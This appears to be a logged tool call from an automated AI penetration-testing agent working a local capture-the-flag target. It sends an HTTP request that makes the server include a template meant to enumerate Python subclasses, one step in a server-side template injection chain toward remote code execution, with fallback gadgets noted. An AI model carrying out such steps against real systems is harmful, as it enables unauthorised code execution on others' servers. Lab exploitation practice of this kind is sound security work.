# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若200且含子类名则记录索引；若500则尝试request.application或lipsum间接路径","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4","keyword":"warning","method":"GET","query-params":"error_type=images/rce_mro_enum.html\u0026error_message=test","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32788/error"},"identifier":"trigger_mro_enum_include","next_movements":[{"content":"触发MRO枚举模板include获取可用子类列表","id":"ssti_exploit_flag","op":"doing"}]}
```

